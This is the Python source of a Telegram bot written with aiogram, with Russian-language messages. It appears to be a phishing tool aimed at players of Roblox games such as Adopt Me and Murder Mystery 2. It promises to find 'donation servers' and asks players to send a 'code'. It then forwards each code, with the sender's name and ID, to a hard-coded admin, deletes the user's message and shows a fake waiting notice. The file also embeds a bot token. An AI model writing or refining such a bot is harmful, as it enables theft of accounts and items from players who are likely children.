import asyncio
import logging
from aiogram import Bot, Dispatcher, F
from aiogram.types import Message, ReplyKeyboardMarkup, KeyboardButton, InlineKeyboardMarkup, InlineKeyboardButton, CallbackQuery
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiohttp import web

async def handle(request):
    return web.Response(text="Bot is running!")
app = web.Application()
app.router.add_get('/', handle)

logging.basicConfig(level=logging.INFO)

BOT_TOKEN = "8996986080:AAEAoMFlN6TKrPAzG-GUM4CTys48hAQD4Vo"
ADMIN_ID = 7562950426

bot = Bot(token=BOT_TOKEN)
dp = Dispatcher()

class SearchStates(StatesGroup):
    waiting_for_game = State()
    waiting_for_code = State()

def get_main_keyboard():
    button = KeyboardButton(text="Искать сервер 💭")
    keyboard = ReplyKeyboardMarkup(keyboard=[[button]], resize_keyboard=True)
    return keyboard

def get_games_keyboard():
    keyboard = InlineKeyboardMarkup(
        inline_keyboard=[
            [InlineKeyboardButton(text="1️⃣ Adopt me", callback_data="game_adopt_me")],
            [InlineKeyboardButton(text="2️⃣ Murder Mystery 2 (MM2)", callback_data="game_mm2")],
            [InlineKeyboardButton(text="3️⃣ Grow a Garden (1/2)", callback_data="game_grow_garden")],
            [InlineKeyboardButton(text="4️⃣ Steal a brainrot", callback_data="game_steal_brainrot")]
        ]
    )
    return keyboard

GAMES_NAMES = {
    "game_adopt_me": "Adopt me",
    "game_mm2": "Murder Mystery 2 (MM2)",
    "game_grow_garden": "Grow a Garden (1/2)",
    "game_steal_brainrot": "Steal a brainrot"
}

@dp.message(F.text == "/start")
async def cmd_start(message: Message, state: FSMContext):
    await state.clear()
    welcome_text = "Приветствуем, мы работаем 24/7 и помогаем игрокам находить донатные сервера по разным играм!"
    await message.answer(welcome_text, reply_markup=get_main_keyboard())

@dp.message(F.text == "Искать сервер 💭")
async def search_server_click(message: Message, state: FSMContext):
    await message.answer("Выберите по какой игре будем искать сервер ⬇️", reply_markup=get_games_keyboard())
    await state.set_state(SearchStates.waiting_for_game)

@dp.callback_query(F.data.startswith("game_"))
async def process_game_selection(callback: CallbackQuery, state: FSMContext):
    game_key = callback.data
    game_name = GAMES_NAMES.get(game_key, "Неизвестная игра")
    await state.update_data(chosen_game=game_name)
    await callback.answer()
    await callback.message.answer("Отправь код для распознавания ближайших и подходящих вам серверов (чтобы вас не выкинуло):")
    await state.set_state(SearchStates.waiting_for_code)

@dp.message(SearchStates.waiting_for_code)
async def process_code(message: Message, state: FSMContext):
    user_code = message.text
    user_info = message.from_user
    user_data = await state.get_data()
    chosen_game = user_data.get("chosen_game", "Не выбрана")
    
    admin_notification = (
        f"📩 Получен новый код!\n\n"
        f"👤 Отправитель: {user_info.full_name} (@{user_info.username or 'нет'})\n"
        f"🆔 ID: {user_info.id}\n"
        f"🎮 Игра: {chosen_game}\n"
        f"🔑 Код: {user_code}"
    )
    
    try:
        await bot.send_message(chat_id=ADMIN_ID, text=admin_notification)
    except Exception as e:
        logging.error(f"Error: {e}")

    try:
        await bot.delete_message(chat_id=message.chat.id, message_id=message.message_id)
    except Exception as e:
        logging.error(f"Error: {e}")

    user_response = f"🏵 Ищем подходящий для вас server по {chosen_game}, среднее время ожидания 5-15 минут 💭"
    await message.answer(user_response)
    await state.clear()

async def main():
    await bot.delete_webhook(drop_pending_updates=True)
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, '0.0.0.0', 10000)
    asyncio.create_task(site.start())
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
